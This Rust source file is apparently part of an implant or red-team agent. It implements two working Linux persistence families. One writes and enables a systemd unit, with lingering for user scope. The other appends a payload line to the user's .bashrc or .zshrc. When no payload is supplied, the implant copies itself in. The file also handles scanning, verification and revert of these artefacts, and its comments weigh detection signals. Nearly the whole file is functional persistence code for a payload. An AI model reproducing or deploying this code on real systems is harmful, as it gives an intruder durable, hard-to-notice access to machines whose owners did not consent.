//! The two Linux persistence families: a systemd user unit, and a line appended
//! to a shell profile.
//!
//! The pure layer they sit on is [`crate::persist_apply`]; the decisions they
//! feed are pinned by `core-rs/testdata/persist-apply-vectors.json` and
//! `persist-linuxfam-vectors.json`. What is left here is the I/O: stat, read,
//! write, and shelling out to systemctl.
//!
//! # Compiled everywhere, registered only on Linux
//!
//! Go gates these behind `//go:build linux` because the file that would
//! otherwise hold the name holds its off-platform stand-in. Nothing in here
//! needs a Linux API — it is `std::fs` and `std::process::Command` — so gating
//! it would only mean this Mac could not exercise the orchestration at all,
//! which is the mistake this branch has now made four times. The REGISTRY is
//! still Linux-only, in [`crate::persist_apply::families_registered`].
//!
//! That is also what lets the tests drive `shell-profile` end to end against a
//! scratch `$HOME` on any Unix, and `systemd-unit`'s file writing with
//! systemctl absent — which is its own honest branch rather than a skipped one.
//!
//! # apply keeps the artefact even when it then fails
//!
//! Once the unit file is on disk it is real, whatever happens next. Every later
//! error carries that artefact alongside it, because a descriptor that
//! disagrees with its own error text — nothing here, "written to X" in the
//! message — is one the teardown ledger cannot act on. For a tool whose
//! anti-goal is leaving something behind that nobody will remove, that is worse
//! than the activation failure itself.

use std::collections::BTreeMap;

use crate::persist_apply::{
    append_occupancy_detail, combine_verdicts, dir_creatable_pub, non_empty,
    occupancy_from_systemctl_cat, refuse_shell_profile_line_injection, refuse_unit_field_injection,
    scope_and_name_from_unit_path, shell_profile_content_hash, shell_profile_from_path,
    shell_profile_line, shell_profile_path, systemctl_args_for_scope, systemd_unit_content,
    systemd_unit_path, unit_description, with_occupied_locator, Applied, ExecFamily, LocateResult,
    ShellProfilePrevious, Swept, PROFILE_DEFAULT, SYSTEMD_SCOPE_DEFAULT,
};
use crate::persist_apply::{
    append_shell_profile_line, contains_shell_profile_line, extract_marker,
    extract_shell_profile_marker, strip_shell_profile_line,
};
use crate::persistwire::{self as pw, Artefact};

/// `$HOME`, or empty — the families refuse rather than guess when it is unset,
/// which is the bug the older install path had when it fell back to `/root`.
fn home() -> String {
    std::env::var("HOME").unwrap_or_default()
}

/// A command's success, stdout and stderr, as Go's `Output()` gives them.
fn output(program: &str, args: &[&str]) -> (bool, String, String, String) {
    match std::process::Command::new(program).args(args).output() {
        Ok(out) => (
            out.status.success(),
            String::from_utf8_lossy(&out.stdout).into_owned(),
            String::from_utf8_lossy(&out.stderr).into_owned(),
            if out.status.success() {
                String::new()
            } else {
                format!("exit status {}", out.status.code().unwrap_or(-1))
            },
        ),
        // A command that could not be spawned at all: no output, and the error
        // text is what the reference's err.Error() would carry.
        Err(e) => (false, String::new(), String::new(), e.to_string()),
    }
}

fn run_quiet(program: &str, args: &[&str]) {
    let _ = std::process::Command::new(program)
        .args(args)
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .status();
}

/// `exec.LookPath`, including ITS ERROR.
///
/// THIS USED TO ANSWER A BARE `bool`, so the caller wrote "unit written to … but
/// systemctl is not available" and stopped, where Go wraps the LookPath error
/// (`persist_apply_linux.go:75`) and an operator reads
/// `… : exec: "systemctl": executable file not found in $PATH`. The difference
/// is not decoration: "not available" and "present but not executable by this
/// user" are different problems with different fixes, and only the second half
/// of the message tells them apart.
///
/// GO'S SPELLING, measured rather than recalled: `exec: "systemctl": executable
/// file not found in $PATH`, and `exec: "systemctl": permission denied` when a
/// candidate exists and cannot be run. Go remembers the FIRST permission error
/// and reports it only if no executable was found anywhere on the path, which
/// is what the `denied` flag below reproduces.
///
/// An UNSET `$PATH` is the not-found case, as it is in Go: `os.Getenv` gives
/// `""` and `SplitList("")` is an empty list, so the loop simply finds nothing.
fn look_path(name: &str) -> Result<(), String> {
    // `denied` is only ever set in the Unix metadata branch below. On Windows
    // the loop uses `is_file()` and never touches it, so declaring it mutable
    // there is an `unused_mut` warning under `-D warnings`.
    #[cfg(unix)]
    let mut denied = false;
    #[cfg(not(unix))]
    let denied = false;
    if let Some(raw) = std::env::var_os("PATH") {
        for dir in std::env::split_paths(&raw) {
            // AN EMPTY ENTRY MEANS THE CURRENT DIRECTORY, which is Go's rule
            // (`if dir == "" { dir = "." }`) and not an oversight to tidy away.
            let dir = if dir.as_os_str().is_empty() {
                std::path::PathBuf::from(".")
            } else {
                dir
            };
            let c = dir.join(name);
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt;
                match std::fs::metadata(&c) {
                    Ok(m) if m.is_file() && m.permissions().mode() & 0o111 != 0 => return Ok(()),
                    // Present, a file, and not executable: Go's remembered
                    // permission error.
                    Ok(m) if m.is_file() => denied = true,
                    Ok(_) => {}
                    Err(e) if e.kind() == std::io::ErrorKind::PermissionDenied => denied = true,
                    Err(_) => {}
                }
            }
            #[cfg(not(unix))]
            {
                if c.is_file() {
                    return Ok(());
                }
            }
        }
    }
    if denied {
        return Err(format!("exec: {name:?}: permission denied"));
    }
    Err(format!(
        "exec: {name:?}: executable file not found in $PATH"
    ))
}

/// `binaryExists` (`persist_probe.go:97`): the same question where only the
/// answer is wanted.
///
/// TWO FUNCTIONS BECAUSE GO HAS TWO. `locate` only branches on whether the
/// manager is there, and inventing a reason it does not use would be a
/// divergence of its own.
fn on_path(name: &str) -> bool {
    look_path(name).is_ok()
}

/// Does `path` exist? Swallows the difference between "absent" and "could not
/// check", which is right ONLY for the probe-only callers (locate, scan) where
/// any stat failure means nothing occupies the name. `verify` stats directly,
/// because there the difference is the whole answer.
fn stat_exists(path: &str) -> bool {
    std::fs::metadata(path).is_ok()
}

#[cfg(unix)]
fn write_mode(path: &str, data: &[u8], mode: u32) -> std::io::Result<()> {
    use std::io::Write;
    use std::os::unix::fs::OpenOptionsExt;
    let mut f = std::fs::OpenOptions::new()
        .write(true)
        .create(true)
        .truncate(true)
        .mode(mode)
        .open(path)?;
    f.write_all(data)
}

#[cfg(not(unix))]
fn write_mode(path: &str, data: &[u8], _mode: u32) -> std::io::Result<()> {
    std::fs::write(path, data)
}

/// The mode the systemd unit FILE is written with.
///
/// THE THREE MODES ARE A CONFORMANCE CONTRACT, carried in
/// `persist-linuxfam-vectors.json` as `unit_file_mode`, `unit_dir_mode` and
/// `profile_file_mode`, and named here so the file has a reader on this side.
/// Review A-I7 (2026-11-30) found them pinned by NOTHING: a string literal in
/// the Go emitter, a bare octal in the Go implementation, and a third literal
/// in `tests/persist_linux_families.rs`. Changing one left both suites green
/// while the two cores wrote different modes on a file in `/etc/systemd/system`.
pub const UNIT_FILE_MODE: u32 = 0o644;

/// The mode the systemd unit DIRECTORY is created with.
///
/// PASSED EXPLICITLY, AND THAT IS THE WHOLE POINT. `std::fs::create_dir_all`
/// asks for `0o777` with no way to say otherwise, and the mode is then masked
/// by the process umask — so under the usual 022 it lands on 0755 and agrees
/// with Go by accident, and under `umask 0` it does not.
/// MEASURED on Hackepeter-2.local (darwin/arm64) 2026-12-08 with two probe
/// programs under `umask 0`: Go `os.MkdirAll(dir, 0755)` -> `0755`, Rust
/// `create_dir_all` -> `0777`. A Rust peer created the unit directory
/// WORLD-WRITABLE where a Go peer did not — a privilege-escalation hole on the
/// directory holding the unit that runs our payload, and a detection signal.
/// `umask 0` is not exotic here: `persist_apply.rs` itself calls a container
/// and a `User=` systemd unit ordinary, and `UMask=0000` is a real unit setting.
pub const UNIT_DIR_MODE: u32 = 0o755;

/// The mode a shell profile is written with when this family CREATES it.
///
/// Only applies on create, on both sides: Go's `os.WriteFile` perm argument and
/// this crate's `write_mode` both leave an existing file's bits alone, which is
/// the common case for a dotfile.
pub const PROFILE_FILE_MODE: u32 = 0o644;

/// `create_dir_all` with an explicit mode on every component.
///
/// The analogue of Go's `os.MkdirAll(path, perm)`. `std::fs::create_dir_all`
/// has no mode argument; `DirBuilder` does, and `recursive(true)` applies it to
/// every component it creates, which is what `MkdirAll` does too.
#[cfg(unix)]
fn create_dir_all_mode(path: &str, mode: u32) -> std::io::Result<()> {
    use std::os::unix::fs::DirBuilderExt;
    std::fs::DirBuilder::new()
        .recursive(true)
        .mode(mode)
        .create(path)
}

#[cfg(not(unix))]
fn create_dir_all_mode(path: &str, _mode: u32) -> std::io::Result<()> {
    std::fs::create_dir_all(path)
}

fn parent_of(path: &str) -> &str {
    path.rsplit_once('/').map(|(d, _)| d).unwrap_or(".")
}

// ── systemd-unit ────────────────────────────────────────────────────────────

/// A systemd unit written into the user's own config, or into
/// `/etc/systemd/system` with root.
pub struct SystemdUnitFamily;

impl ExecFamily for SystemdUnitFamily {
    fn apply(&self, params: &BTreeMap<String, String>) -> Applied {
        let empty = String::new();
        let payload = {
            let p = params.get("payload").unwrap_or(&empty);
            if p.is_empty() {
                // The console supplied nothing, so the implant copies ITSELF in
                // rather than refusing outright. No longer the technique's
                // identity — the catalogue carries that — only a last resort.
                crate::persist::linux_target_binary()
            } else {
                p.clone()
            }
        };
        let name = non_empty(
            params.get("name").unwrap_or(&empty),
            crate::persist::LINUX_SERVICE_NAME,
        )
        .to_string();
        let scope =
            non_empty(params.get("scope").unwrap_or(&empty), SYSTEMD_SCOPE_DEFAULT).to_string();
        let description = params.get("description").cloned().unwrap_or_default();
        let marker = params.get("marker").cloned().unwrap_or_default();

        let unit_path = match systemd_unit_path(&scope, &name, &home()) {
            Ok(p) => p,
            Err(e) => return Applied::refused(e),
        };
        // These three are about to be written straight into unit-file text. In
        // the console-driven flow they already passed the catalogue's wider
        // refusal list, but `persist apply` is directly invocable and must not
        // assume that happened — the same premise behind the name check
        // systemd_unit_path just ran.
        for (field, value) in [
            ("payload", &payload),
            ("description", &description),
            ("marker", &marker),
        ] {
            if let Err(e) = refuse_unit_field_injection(field, value) {
                return Applied::refused(e);
            }
        }

        if let Err(e) = create_dir_all_mode(parent_of(&unit_path), UNIT_DIR_MODE) {
            return Applied::refused(format!("creating unit directory for {unit_path}: {e}"));
        }
        let content = systemd_unit_content(&payload, &description, &marker);
        if let Err(e) = write_mode(&unit_path, content.as_bytes(), UNIT_FILE_MODE) {
            return Applied::refused(format!("writing unit {unit_path}: {e}"));
        }

        // THE FILE IS REAL FROM HERE ON. Every error below carries this
        // artefact; see the module docs on why.
        let arts = vec![Artefact {
            kind: pw::Kind::Discrete,
            locator: unit_path.clone(),
            previous: String::new(),
            previous_existed: false,
        }];

        if let Err(why) = look_path("systemctl") {
            // The unit is on disk but there is nothing to activate it with.
            // Reported honestly rather than claiming it is running: a write
            // that lands and an activation that fails is a failure, not a
            // partial success.
            //
            // AND THE REASON TRAVELS, as Go's `%w` carries it: "not available"
            // alone leaves an operator unable to tell a missing systemctl from
            // one they are not allowed to run.
            return Applied::partial(
                arts,
                format!("unit written to {unit_path} but systemctl is not available: {why}"),
            );
        }
        let sysctl = systemctl_args_for_scope(&scope);
        let mut reload: Vec<&str> = sysctl.to_vec();
        reload.push("daemon-reload");
        let (ok, _, stderr, _) = output("systemctl", &reload);
        if !ok {
            return Applied::partial(
                arts,
                format!(
                    "unit written to {unit_path} but systemctl daemon-reload failed: {}",
                    stderr.trim()
                ),
            );
        }
        let mut enable: Vec<&str> = sysctl.to_vec();
        enable.extend_from_slice(&["enable", "--now", &name]);
        let (ok, _, stderr, _) = output("systemctl", &enable);
        if !ok {
            return Applied::partial(
                arts,
                format!(
                    "unit written to {unit_path} but systemctl enable --now failed: {}",
                    stderr.trim()
                ),
            );
        }
        if scope == "user" {
            // Lingering, so the unit survives logout. Best effort: without it
            // the unit is written and simply does not start until somebody logs
            // in, which looks like a failed install and is not one.
            if let Ok(user) = std::env::var("USER") {
                if !user.is_empty() {
                    run_quiet("loginctl", &["enable-linger", &user]);
                }
            }
        }
        Applied::done(arts)
    }

    /// Best effort on everything EXCEPT the file coming off disk, which is the
    /// one thing revert must not get wrong. Problems are COLLECTED and the loop
    /// carries on: leaving as little behind as it can is the goal, and the
    /// operator gets every reason at once.
    fn revert(&self, arts: &[Artefact]) -> Result<(), String> {
        let mut problems = Vec::new();
        for a in arts {
            if a.kind != pw::Kind::Discrete {
                problems.push(format!(
                    "{}: systemd-unit only produces discrete artefacts, got {:?}",
                    a.locator,
                    a.kind.as_str()
                ));
                continue;
            }
            let (scope, name) = match scope_and_name_from_unit_path(&a.locator, &home()) {
                Ok(v) => v,
                Err(e) => {
                    problems.push(e);
                    continue;
                }
            };
            let sysctl = systemctl_args_for_scope(&scope);
            let mut stop: Vec<&str> = sysctl.to_vec();
            stop.extend_from_slice(&["stop", &name]);
            run_quiet("systemctl", &stop);
            let mut disable: Vec<&str> = sysctl.to_vec();
            disable.extend_from_slice(&["disable", &name]);
            run_quiet("systemctl", &disable);

            match std::fs::remove_file(&a.locator) {
                Ok(()) => {}
                Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
                Err(e) => {
                    problems.push(format!("removing {}: {e}", a.locator));
                    continue;
                }
            }
            let mut reload: Vec<&str> = sysctl.to_vec();
            reload.push("daemon-reload");
            run_quiet("systemctl", &reload);
        }
        if !problems.is_empty() {
            return Err(format!("revert incomplete: {}", problems.join("; ")));
        }
        Ok(())
    }

    fn verify(&self, arts: &[Artefact]) -> Result<pw::Verdict, String> {
        if arts.is_empty() {
            return Err("no artefacts in descriptor".into());
        }
        let (mut saw_present, mut saw_absent) = (false, false);
        for a in arts {
            if a.kind != pw::Kind::Discrete {
                return Err(format!(
                    "{}: systemd-unit only produces discrete artefacts, got {:?}",
                    a.locator,
                    a.kind.as_str()
                ));
            }
            match std::fs::metadata(&a.locator) {
                Ok(_) => saw_present = true,
                Err(e) if e.kind() == std::io::ErrorKind::NotFound => saw_absent = true,
                // Permission denied or similar: this probe COULD NOT LOOK, so
                // it must not be read as "it is gone".
                Err(_) => return Ok(pw::Verdict::Unknown),
            }
        }
        Ok(combine_verdicts(saw_present, saw_absent))
    }

    fn locate(&self, params: &BTreeMap<String, String>) -> Result<LocateResult, String> {
        let empty = String::new();
        let name = non_empty(
            params.get("name").unwrap_or(&empty),
            crate::persist::LINUX_SERVICE_NAME,
        )
        .to_string();
        let scope =
            non_empty(params.get("scope").unwrap_or(&empty), SYSTEMD_SCOPE_DEFAULT).to_string();

        let unit_path = match systemd_unit_path(&scope, &name, &home()) {
            Ok(p) => p,
            // An unusable name or scope is an ANSWER, not a failure: the
            // console asked whether an install could go there and the reason is
            // why it cannot.
            Err(e) => {
                return Ok(LocateResult {
                    feasible: false,
                    occupied: false,
                    reason: e,
                })
            }
        };

        if !on_path("systemctl") {
            // NO systemctl MEANS THE BROAD SEARCH CANNOT RUN AT ALL — the same
            // "could not ask" shape a reachable-but-failing manager reports,
            // not the weaker "nothing found". A missing binary is STRICTLY LESS
            // information than a bus failure, so it must not be treated as more
            // conclusive. The own-path stat still runs first, because a real
            // file at exactly the path this family would write to is a genuine
            // collision worth naming even without systemctl.
            if stat_exists(&unit_path) {
                return Ok(LocateResult {
                    feasible: false,
                    occupied: true,
                    reason: format!("occupied by {unit_path}"),
                });
            }
            return Ok(LocateResult {
                feasible: false,
                occupied: true,
                reason: "could not determine occupancy, refusing conservatively (systemctl not found in PATH)"
                    .into(),
            });
        }

        let mut cat: Vec<&str> = systemctl_args_for_scope(&scope).to_vec();
        let unit = format!("{name}.service");
        cat.extend_from_slice(&["cat", &unit]);
        let (ok, stdout, stderr, err_text) = output("systemctl", &cat);
        let (occupied, detail) = occupancy_from_systemctl_cat(
            ok,
            &stdout,
            &stderr,
            &err_text,
            &name,
            &unit_path,
            // DEFERRED: see occupancy_from_systemctl_cat for why this stat is
            // worth not making when the answer is already known.
            || stat_exists(&unit_path),
        );

        if scope == "system" && !is_root() {
            return Ok(LocateResult {
                feasible: false,
                occupied,
                reason: append_occupancy_detail("scope=system needs root", &detail),
            });
        }
        let feasible = dir_creatable_pub(&unit_path);
        let base = if feasible {
            "systemd-unit location creatable"
        } else {
            "systemd-unit location not writable"
        };
        Ok(LocateResult {
            feasible,
            occupied,
            reason: append_occupancy_detail(base, &detail),
        })
    }

    /// Every unit this family recognises, with any marker on it.
    ///
    /// THE USER DIRECTORY IS SEARCHED FIRST, so a console showing the first hit
    /// shows the one an unprivileged install would have made. A file with NO
    /// marker is still a hit: a third party's unit has to reach the console, or
    /// the collision is hidden.
    fn scan(&self) -> Swept {
        let mut dirs: Vec<String> = Vec::new();
        let mut problems: Vec<String> = Vec::new();
        let h = home();
        if h.is_empty() {
            problems.push("the user unit directory could not be anchored, $HOME is unset".into());
        } else {
            dirs.push(format!(
                "{h}/{}",
                crate::persist_apply::UNIT_USER_DIR_UNDER_HOME
            ));
        }
        dirs.push(crate::persist_apply::UNIT_SYSTEM_DIR.to_string());

        let mut hits = Vec::new();
        for dir in &dirs {
            let entries = match std::fs::read_dir(dir) {
                Ok(e) => e,
                Err(e) if e.kind() == std::io::ErrorKind::NotFound => continue,
                Err(e) => {
                    problems.push(format!("{dir}: {e}"));
                    continue;
                }
            };
            // READ IN NAME ORDER, because read_dir's order is the
            // filesystem's and a scan's output order is what a console lists.
            let mut names: Vec<String> = entries
                .flatten()
                .filter(|e| !e.path().is_dir())
                .map(|e| e.file_name().to_string_lossy().into_owned())
                .filter(|n| n.ends_with(crate::persist_apply::UNIT_SUFFIX))
                .collect();
            names.sort();
            for n in names {
                let path = format!("{dir}/{n}");
                let marker = match std::fs::read_to_string(&path) {
                    Ok(body) => extract_marker(&unit_description(&body)),
                    Err(e) if e.kind() == std::io::ErrorKind::NotFound => continue,
                    Err(e) => {
                        problems.push(format!("{path}: {e}"));
                        String::new()
                    }
                };
                hits.push(pw::ScanHit {
                    locator: path,
                    marker,
                });
            }
        }
        // HITS AND PROBLEMS TOGETHER: a partial answer, labelled as partial,
        // rather than either half alone. This comment stood above a
        // `return Err(problems.join("; "))` that threw `hits` away — and the
        // most reachable case is the one three lines up, `$HOME` unset, which
        // the reference's own comment calls "the normal environment for a rascal
        // persisted as a system-scope systemd service". On exactly that host
        // this answered an error and ZERO locators while a Go rascal beside it
        // answered the error AND every unit it found in /etc/systemd/system.
        Swept { hits, problems }
    }

    fn artefact_kind(&self) -> pw::Kind {
        pw::Kind::Discrete
    }
}

#[cfg(unix)]
fn is_root() -> bool {
    unsafe { libc::geteuid() == 0 }
}

#[cfg(not(unix))]
fn is_root() -> bool {
    false
}

// ── shell-profile ───────────────────────────────────────────────────────────

/// One line appended to `~/.bashrc` or `~/.zshrc`.
///
/// A SLOT, not a discrete artefact: the locator is a file that already belongs
/// to the user, and the install is an edit. Removing it means restoring what
/// was there, never deleting the file — unless the install created it.
pub struct ShellProfileFamily;

impl ExecFamily for ShellProfileFamily {
    /// IDEMPOTENT: if our exact line is already the file's last line, nothing
    /// is written and the artefact still describes it. A second apply must not
    /// append a duplicate, because `revert` can only undo one.
    fn apply(&self, params: &BTreeMap<String, String>) -> Applied {
        let empty = String::new();
        let payload = {
            let p = params.get("payload").unwrap_or(&empty);
            if p.is_empty() {
                crate::persist::linux_target_binary()
            } else {
                p.clone()
            }
        };
        let profile =
            non_empty(params.get("profile").unwrap_or(&empty), PROFILE_DEFAULT).to_string();
        let marker = params.get("marker").cloned().unwrap_or_default();

        for (field, value) in [("payload", &payload), ("marker", &marker)] {
            if let Err(e) = refuse_shell_profile_line_injection(field, value) {
                return Applied::refused(e);
            }
        }

        let path = match shell_profile_path(&profile, &home()) {
            Ok(p) => p,
            Err(e) => return Applied::refused(e),
        };
        let line = shell_profile_line(&payload, &marker);

        let (content, existed) = match std::fs::read(&path) {
            Ok(c) => (c, true),
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => (Vec::new(), false),
            Err(e) => return Applied::refused(format!("reading {path}: {e}")),
        };

        // If our line is already the last one, what came before it IS the
        // original — so a re-apply records the same previous value the first
        // one did rather than recording its own edit as the baseline.
        let (original, already_installed) = match strip_shell_profile_line(&content, &line) {
            Some(o) => (o, true),
            None => (content.clone(), false),
        };
        let prev = ShellProfilePrevious {
            existed,
            hash: shell_profile_content_hash(&original),
            line: line.clone(),
        };

        if !already_installed {
            // NOTHING IS WRITTEN BEFORE THIS POINT, so a failure here carries no
            // artefact — unlike the systemd family, where the unit file is real
            // from its write onward and every later failure has to carry it.
            if let Err(e) = write_mode(
                &path,
                &append_shell_profile_line(&content, &line),
                PROFILE_FILE_MODE,
            ) {
                return Applied::refused(format!("writing {path}: {e}"));
            }
        }

        Applied::done(vec![Artefact {
            kind: pw::Kind::Slot,
            locator: path,
            previous: prev.encode(),
            // ALWAYS true at the top level, with the real existed/absent
            // distinction inside `previous`: the wire format refuses a
            // non-empty previous paired with previous_existed=false, and this
            // family's previous is never empty — it always carries at least a
            // hash and the line, both of which revert needs even when the file
            // did not exist before.
            previous_existed: true,
        }])
    }

    /// CONSERVATIVE: it refuses to rewrite a file whose shape is not the one
    /// the install left. The file belongs to the user, so "cannot safely tell
    /// what changed" is never licence to guess.
    fn revert(&self, arts: &[Artefact]) -> Result<(), String> {
        let mut problems = Vec::new();
        for a in arts {
            if a.kind != pw::Kind::Slot {
                problems.push(format!(
                    "{}: shell-profile only produces slot artefacts, got {:?}",
                    a.locator,
                    a.kind.as_str()
                ));
                continue;
            }
            if let Err(e) = shell_profile_from_path(&a.locator, &home()) {
                problems.push(e);
                continue;
            }
            let prev = match ShellProfilePrevious::decode(&a.previous) {
                Ok(p) => p,
                Err(e) => {
                    problems.push(format!("{}: {e}", a.locator));
                    continue;
                }
            };
            let current = match std::fs::read(&a.locator) {
                Ok(c) => c,
                // Already gone: nothing to undo, and not a problem.
                Err(e) if e.kind() == std::io::ErrorKind::NotFound => continue,
                Err(e) => {
                    problems.push(format!("reading {}: {e}", a.locator));
                    continue;
                }
            };
            let Some(original) = strip_shell_profile_line(&current, &prev.line) else {
                problems.push(format!(
                    "{}: our line is not where install left it — changed since install, \
                     refusing to rewrite it",
                    a.locator
                ));
                continue;
            };
            if shell_profile_content_hash(&original) != prev.hash {
                problems.push(format!(
                    "{}: content besides our line no longer matches what install recorded — \
                     changed since install, refusing to rewrite it",
                    a.locator
                ));
                continue;
            }
            // THE DISTINCTION THE HASH CANNOT CARRY: the install created the
            // file, so reverting means removing it — not writing back an empty
            // one, which would leave an artefact of our own behind.
            if !prev.existed && original.is_empty() {
                match std::fs::remove_file(&a.locator) {
                    Ok(()) => {}
                    Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
                    Err(e) => problems.push(format!("removing {}: {e}", a.locator)),
                }
                continue;
            }
            if let Err(e) = write_mode(&a.locator, &original, PROFILE_FILE_MODE) {
                problems.push(format!("restoring {}: {e}", a.locator));
            }
        }
        if !problems.is_empty() {
            return Err(format!("revert incomplete: {}", problems.join("; ")));
        }
        Ok(())
    }

    fn verify(&self, arts: &[Artefact]) -> Result<pw::Verdict, String> {
        if arts.is_empty() {
            return Err("no artefacts in descriptor".into());
        }
        let (mut saw_present, mut saw_absent) = (false, false);
        for a in arts {
            if a.kind != pw::Kind::Slot {
                return Err(format!(
                    "{}: shell-profile only produces slot artefacts, got {:?}",
                    a.locator,
                    a.kind.as_str()
                ));
            }
            shell_profile_from_path(&a.locator, &home())?;
            let prev = ShellProfilePrevious::decode(&a.previous)
                .map_err(|e| format!("{}: {e}", a.locator))?;
            match std::fs::read(&a.locator) {
                Ok(content) => {
                    // ANYWHERE IN THE FILE, not only at the end: a later edit
                    // may have appended something after our line, which leaves
                    // the line installed even though revert could no longer
                    // undo it byte-exactly. Those are different questions.
                    if contains_shell_profile_line(&content, &prev.line) {
                        saw_present = true;
                    } else {
                        saw_absent = true;
                    }
                }
                Err(e) if e.kind() == std::io::ErrorKind::NotFound => saw_absent = true,
                Err(_) => return Ok(pw::Verdict::Unknown),
            }
        }
        Ok(combine_verdicts(saw_present, saw_absent))
    }

    fn locate(&self, params: &BTreeMap<String, String>) -> Result<LocateResult, String> {
        let empty = String::new();
        let profile =
            non_empty(params.get("profile").unwrap_or(&empty), PROFILE_DEFAULT).to_string();
        let path = match shell_profile_path(&profile, &home()) {
            Ok(p) => p,
            Err(e) => {
                return Ok(LocateResult {
                    feasible: false,
                    occupied: false,
                    reason: e,
                })
            }
        };
        let payload = {
            let p = params.get("payload").unwrap_or(&empty);
            if p.is_empty() {
                crate::persist::linux_target_binary()
            } else {
                p.clone()
            }
        };
        let line = shell_profile_line(&payload, params.get("marker").unwrap_or(&empty));

        // OCCUPIED MEANS *OUR EXACT LINE* IS ALREADY THERE, which is a
        // narrower question than systemd-unit's: the file itself always
        // belongs to somebody, so its mere existence is not a collision.
        let occupied = std::fs::read(&path)
            .map(|c| contains_shell_profile_line(&c, &line))
            .unwrap_or(false);

        let feasible = dir_creatable_pub(&path);
        let base = if feasible {
            "shell-profile location writable"
        } else {
            "shell-profile location not writable"
        };
        Ok(LocateResult {
            feasible,
            occupied,
            reason: with_occupied_locator(occupied, &path, base),
        })
    }

    /// EVERY MARKED LINE IS ITS OWN HIT, at the same locator: a profile can
    /// carry several of our lines from several installs, and each marker has to
    /// reach the console separately. A profile with none is one hit with an
    /// empty marker, because the file exists and is a place we would install.
    ///
    /// WITH NO `$HOME` IT REFUSES OUTRIGHT, which is an asymmetry with
    /// systemd-unit: that family still has `/etc/systemd/system` to search, and
    /// this one has no path that does not start at `$HOME`.
    fn scan(&self) -> Swept {
        let h = home();
        if h.is_empty() {
            // A problem and no hits, which is honest: without $HOME there is no
            // path to have looked at, so there is nothing this could have found.
            return Swept {
                hits: Vec::new(),
                problems: vec![
                    "shell-profile: $HOME is unset, cannot anchor its known paths".into(),
                ],
            };
        }
        let mut hits = Vec::new();
        let mut problems = Vec::new();
        for profile in ["bashrc", "zshrc"] {
            let path = match shell_profile_path(profile, &h) {
                Ok(p) => p,
                Err(e) => {
                    problems.push(format!("{profile}: {e}"));
                    continue;
                }
            };
            let content = match std::fs::read(&path) {
                Ok(c) => c,
                // Genuinely absent: nothing at this locator to report, which
                // is different from a file carrying no marker.
                Err(e) if e.kind() == std::io::ErrorKind::NotFound => continue,
                Err(e) => {
                    problems.push(format!("{path}: {e}"));
                    continue;
                }
            };
            let text = String::from_utf8_lossy(&content);
            let mut marked_any = false;
            for l in text.split('\n') {
                let m = extract_shell_profile_marker(l);
                if !m.is_empty() {
                    hits.push(pw::ScanHit {
                        locator: path.clone(),
                        marker: m,
                    });
                    marked_any = true;
                }
            }
            if !marked_any {
                hits.push(pw::ScanHit {
                    locator: path,
                    marker: String::new(),
                });
            }
        }
        // BOTH HALVES, for R48's reason: a profile this sweep could not read
        // and a profile it found a marker in are two different facts, and
        // returning only the first loses the second.
        Swept { hits, problems }
    }

    fn artefact_kind(&self) -> pw::Kind {
        pw::Kind::Slot
    }
}

pub static SYSTEMD_UNIT: SystemdUnitFamily = SystemdUnitFamily;
pub static SHELL_PROFILE: ShellProfileFamily = ShellProfileFamily;
